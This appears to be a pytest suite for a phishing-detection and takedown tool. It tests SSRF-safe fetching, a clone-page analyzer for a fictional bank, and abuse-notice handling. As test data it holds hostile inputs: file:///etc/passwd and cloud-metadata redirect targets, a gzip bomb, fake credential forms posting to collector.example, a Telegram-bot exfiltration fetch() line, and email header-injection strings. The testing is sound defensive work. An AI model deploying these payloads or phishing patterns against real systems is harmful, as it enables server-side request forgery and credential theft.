"""Standard-library tests for the phishing core. No network and no app import."""
from __future__ import annotations

import gzip
import socket
import threading
import time
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from app.phishing import analyzer, safe_fetch, takedown

PUBLIC = "93.184.215.14"


def _dns(*ips):
    return lambda host, port, type=None: [(2, 1, 6, "", (ip, port)) for ip in ips]


# ---------- URL and address policy ----------
@pytest.mark.parametrize("url,code", [
    ("ftp://example.com/", "scheme_not_allowed"), ("file:///etc/passwd", "scheme_not_allowed"),
    ("http://user:pw@example.com/", "credentials_in_url"), ("http://example.com:22/", "port_not_allowed"),
    ("http://example.com:99999/", "invalid_url"), ("http://exa mple.com/", "invalid_url"),
    ("http://example.com\\@127.0.0.1/", "invalid_url"), ("http://a.com/\r\nX: y", "invalid_url"),
    ("http:///x", "invalid_url"), ("", "invalid_url"),
])
def test_rejects_unsafe_urls(url, code):
    with pytest.raises(safe_fetch.FetchError) as err:
        safe_fetch.parse_target(url)
    assert err.value.code == code and err.value.blocked


@pytest.mark.parametrize("ip", [
    "127.0.0.1", "10.0.0.5", "172.17.0.1", "192.168.1.1", "169.254.169.254", "100.64.0.1", "0.0.0.0",
    "224.0.0.1", "255.255.255.255", "::1", "fe80::1%eth0", "fd00::1", "::ffff:127.0.0.1",
    "::ffff:169.254.169.254", "64:ff9b::a9fe:a9fe", "2002:7f00:1::", "garbage",
])
def test_non_public_addresses_are_refused(ip):
    assert not safe_fetch.is_public_ip(ip)


def test_public_addresses_are_accepted():
    assert safe_fetch.is_public_ip(PUBLIC) and safe_fetch.is_public_ip("2606:4700:4700::1111")


def test_the_local_search_suffix_is_never_used():
    asked = []

    def resolver(host, port, type=None):
        asked.append(host)
        return _dns(PUBLIC)(host, port)
    for host in ("gone.example.com", "192.0.2.1", "127.1", "0x7f000001", "2606:4700:4700::1111", "localhost"):
        safe_fetch.resolve_public(host, 443, resolver)
    assert asked == ["gone.example.com.", "192.0.2.1", "127.1", "0x7f000001", "2606:4700:4700::1111", "localhost"]


def test_mixed_dns_answers_are_refused():
    with pytest.raises(safe_fetch.FetchError) as err:
        safe_fetch.resolve_public("evil.example", 80, _dns(PUBLIC, "127.0.0.1"))
    assert err.value.code == "address_not_public"


@pytest.mark.parametrize("host", ["2130706433", "0x7f000001", "0177.0.0.1", "127.1"])
def test_alternate_loopback_spellings_are_refused(host):
    with pytest.raises(safe_fetch.FetchError):
        safe_fetch.fetch(f"http://{host}/", total_timeout=3)


# ---------- transport, against a hostile local server ----------
class _Hostile(BaseHTTPRequestHandler):
    seen: list = []

    def log_message(self, *args):
        pass

    def _reply(self, body=b"", status=200, **headers):
        self.send_response(status)
        for key, value in headers.items():
            self.send_header(key.replace("_", "-"), value)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self.seen.append((self.path, dict(self.headers)))
        try:
            if self.path == "/loop":
                self._reply(status=302, Location="/loop")
            elif self.path == "/meta":
                self._reply(status=302, Location="http://169.254.169.254/latest/meta-data/")
            elif self.path == "/file":
                self._reply(status=302, Location="file:///etc/passwd")
            elif self.path == "/hop":
                self._reply(status=301, Location="/ok?a=1")
            elif self.path == "/big":
                self._reply(b"A" * 300_000)
            elif self.path == "/bomb":
                self._reply(gzip.compress(b"\0" * 20_000_000), Content_Encoding="gzip")
            elif self.path == "/drip":
                self.send_response(200)
                self.end_headers()
                for _ in range(100):
                    self.wfile.write(b"x")
                    self.wfile.flush()
                    time.sleep(0.1)
            else:
                self._reply(b"<title>ok</title>", Content_Type="text/html", Set_Cookie="a=b")
        except OSError:
            pass


@pytest.fixture()
def hostile():
    server = ThreadingHTTPServer(("127.0.0.1", 0), _Hostile)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    _Hostile.seen = []
    dialed = []

    def opener(target, ip, timeout):
        dialed.append(ip)
        return socket.create_connection(server.server_address, timeout=timeout), None

    def resolver(host, port, type=None):
        return _dns(host if host[0].isdigit() else PUBLIC)(host, port)

    def go(path, **kw):
        return safe_fetch.fetch(f"http://evil.example{path}", resolver=resolver, opener=opener, **kw)

    go.dialed = dialed
    yield go
    server.shutdown()
    server.server_close()


def test_fetch_follows_relative_redirect_without_cookies(hostile):
    got = hostile("/hop")
    assert got.status == 200 and got.final_url == "http://evil.example/ok?a=1"
    assert [r["status"] for r in got.redirects] == [301]
    assert "set-cookie" not in got.headers
    path, headers = _Hostile.seen[-1]
    assert path == "/ok?a=1" and headers["Host"] == "evil.example"
    assert "Cookie" not in headers and "Authorization" not in headers


@pytest.mark.parametrize("path,code", [("/meta", "address_not_public"), ("/file", "scheme_not_allowed")])
def test_redirects_are_checked_again(hostile, path, code):
    with pytest.raises(safe_fetch.FetchError) as err:
        hostile(path)
    assert err.value.code == code and hostile.dialed == [PUBLIC]


def test_redirect_loop_size_and_decompression_are_bounded(hostile):
    with pytest.raises(safe_fetch.FetchError) as err:
        hostile("/loop")
    assert err.value.code == "too_many_redirects"
    big = hostile("/big", max_bytes=1000)
    assert len(big.body) == 1000 and big.truncated
    bomb = hostile("/bomb", max_bytes=100_000)
    assert len(bomb.body) == 100_000 and bomb.truncated


def test_slow_drip_cannot_outlast_the_total_timeout(hostile):
    started = time.monotonic()
    with pytest.raises(safe_fetch.FetchError) as err:
        hostile("/drip", total_timeout=1.0)
    assert err.value.code == "timeout" and time.monotonic() - started < 3


# ---------- analysis ----------
BRAND = analyzer.BrandProfile("Banco Aurora", ["bancoaurora.example"], ["AuroraPay"])
OFFICIAL = "<html><head><title>Banco Aurora</title></head><body>" + "".join(
    f"<div><section><h2>Produto {i}</h2><p>Conta digital Aurora com cartão, investimentos e "
    f"seguros pensados para o cliente número {i}</p></section></div>" for i in range(20)) + "</body></html>"


def run(html, url="https://neutral-host.example/x", **kw):
    return analyzer.analyze(html, url, BRAND, **kw)


def names(result):
    return {f["name"] for f in result["factors"]}


def test_clone_on_a_neutral_domain_is_detected():
    html = OFFICIAL.replace("</body>", "<form action='https://collector.example/p'>"
                            "<input name='cpf'><input type='password' name='s'></form></body>")
    r = run(html, reference=analyzer.extract(OFFICIAL, "https://bancoaurora.example/"))
    assert r["verdict"] == "phishing_likely"
    assert {"brand_in_title", "text_copy", "layout_copy", "asks_password", "asks_national_id",
            "external_form"} <= names(r)
    assert r["score"] == min(100, sum(f["points"] for f in r["factors"]))


def test_clone_that_never_names_the_brand_is_still_caught_by_icon_and_layout():
    html = OFFICIAL.replace("Banco Aurora", "Acesso").replace("Aurora", "").replace(
        "</body>", "<form><input type='password'></form></body>")
    r = run(html, reference=analyzer.extract(OFFICIAL, "https://bancoaurora.example/"),
            favicon="f" * 64, reference_favicon="f" * 64)
    assert r["verdict"] == "phishing_likely" and "favicon_match" in names(r)
    assert not {"brand_in_title", "brand_in_text"} & names(r)


@pytest.mark.parametrize("html", [
    "<title>Notícias</title><p>O Banco Aurora anunciou resultados.</p>",
    "<title>Blog</title><p>Banco Aurora</p><form><input type=password></form>",
    "<title>Loja</title><form><input type=password name=senha></form>",
])
def test_news_and_unrelated_logins_are_not_phishing(html):
    assert run(html)["verdict"] == "low"


def test_brand_page_asking_for_card_and_password_is_enough_without_comparison():
    r = run("<title>Banco Aurora</title><form><input type=password><input name=cvv></form>")
    assert r["verdict"] == "phishing_likely" and r["score"] == 60


def test_official_site_unavailable_page_and_lookalike_suffix():
    assert run(OFFICIAL, url="https://www.bancoaurora.example/")["verdict"] == "official"
    assert run(OFFICIAL, http_status=404)["verdict"] == "unavailable"
    assert run(OFFICIAL, url="https://bancoaurora.example.evil.test/")["verdict"] != "official"
    assert run(OFFICIAL, url="https://notbancoaurora.example/")["verdict"] != "official"


def test_script_only_page_is_inconclusive_not_safe():
    r = run("<html><body><div id=root></div><script src=/a.js></script></body></html>")
    assert r["verdict"] == "inconclusive" and r["facts"]["needs_render"]


def test_telegram_exfiltration_is_flagged_without_keeping_the_token():
    r = run("<title>Banco Aurora</title><form><input type=password></form>"
            "<script>fetch('https://api.telegram.org/bot123456:SECRETTOKEN/sendMessage')</script>")
    assert "telegram_exfil" in names(r) and r["verdict"] == "phishing_likely"
    assert "SECRETTOKEN" not in repr(r)


def test_hostile_markup_stays_bounded():
    started = time.monotonic()
    run("<div>" * 100_000 + "<!--" + "<a href='http://[bad'>" * 5000)
    run("<" * 200_000)
    assert time.monotonic() - started < 10


def test_charset_fallbacks():
    assert analyzer.decode_body("ação".encode("latin-1"), "text/html; charset=iso-8859-1") == "ação"
    assert analyzer.decode_body("ação".encode(), "text/html; charset=nope") == "ação"


# ---------- takedown ----------
NOW = datetime(2026, 12, 27, 12, tzinfo=timezone.utc)


def test_only_published_abuse_contacts_are_used():
    doc = {"entities": [
        {"roles": ["registrant"], "vcardArray": ["vcard", [["email", {}, "text", "owner@x.example"]]]},
        {"roles": ["registrar"], "entities": [{"roles": ["abuse"], "vcardArray": ["vcard", [
            ["email", {}, "text", "Abuse@Registrar.example"],
            ["email", {}, "text", "bad\r\nBcc: v@x.example"]]]}]}]}
    assert takedown.abuse_emails(doc) == ["abuse@registrar.example"]
    for junk in (None, [], {"entities": "x"}, {"entities": [None, {"roles": ["abuse"], "vcardArray": 1}]}):
        assert takedown.abuse_emails(junk) == []


def test_notice_states_only_observed_facts_and_defangs():
    subject, body = takedown.build_notice(
        brand="Aurora\r\nBcc: x", official_domains=["bancoaurora.example"],
        url="https://evil.example/a.html", host="evil.example", ip=PUBLIC, observed_at=NOW,
        content_sha256="ab" * 32, factors=[{"reason": "The page asks for a password."}], language="pt")
    assert "\n" not in subject and "\r" not in subject
    assert "hxxps://evil[.]example/a.html" in body and "https://evil.example" not in body
    assert "ab" * 32 in body and "A página pede uma senha." in body


@pytest.mark.parametrize("kw,expected", [
    ({"error_code": "dns_failure"}, "offline"), ({"error_code": "timeout"}, "inconclusive"),
    ({"error_code": "address_not_public"}, "inconclusive"),
    ({"http_status": 404}, "offline"), ({"http_status": 403}, "inconclusive"),
    ({"http_status": 503}, "inconclusive"), ({"http_status": 200, "verdict": "suspicious"}, "online"),
    ({"http_status": 200, "verdict": "low", "same_content": True}, "online"),
    ({"http_status": 200, "verdict": "low"}, "changed"),
    ({"http_status": 200, "verdict": "inconclusive"}, "inconclusive"),
])
def test_blocks_are_never_mistaken_for_removal(kw, expected):
    assert takedown.classify_check(**kw) == expected


def _step(status, outcome, minutes, since=None, until=None):
    return takedown.apply_check(status=status, outcome=outcome, offline_since=since,
                                monitor_until=until, now=NOW + timedelta(minutes=minutes))


def test_removal_needs_sustained_offline_even_with_frequent_checks():
    first = _step("notified", "offline", 0)
    assert first["status"] == "notified"
    second = _step("notified", "offline", 20, first["offline_since"])
    assert second["status"] == "notified"
    third = _step("notified", "offline", 31, second["offline_since"])
    assert third["status"] == "removed"
    assert third["monitor_until"] == NOW + timedelta(minutes=31, days=15)
    assert _step("notified", "online", 31, second["offline_since"])["offline_since"] is None


def test_naive_database_timestamps_are_read_as_utc():
    assert _step("notified", "offline", 40, NOW.replace(tzinfo=None))["status"] == "removed"


def test_reappearance_and_closing():
    until = NOW + timedelta(days=15)
    assert _step("removed", "online", 60, None, until)["status"] == "reappeared"
    assert _step("removed", "offline", 60, NOW, until)["status"] == "removed"
    late = 15 * 24 * 60 + 1
    assert _step("removed", "offline", late, NOW, until)["status"] == "closed"
    assert _step("removed", "inconclusive", late, NOW, until)["status"] == "removed"


def test_transitions():
    assert takedown.can_transition("draft", "notified")
    assert not takedown.can_transition("draft", "removed")
    assert not takedown.can_transition("closed", "notified")
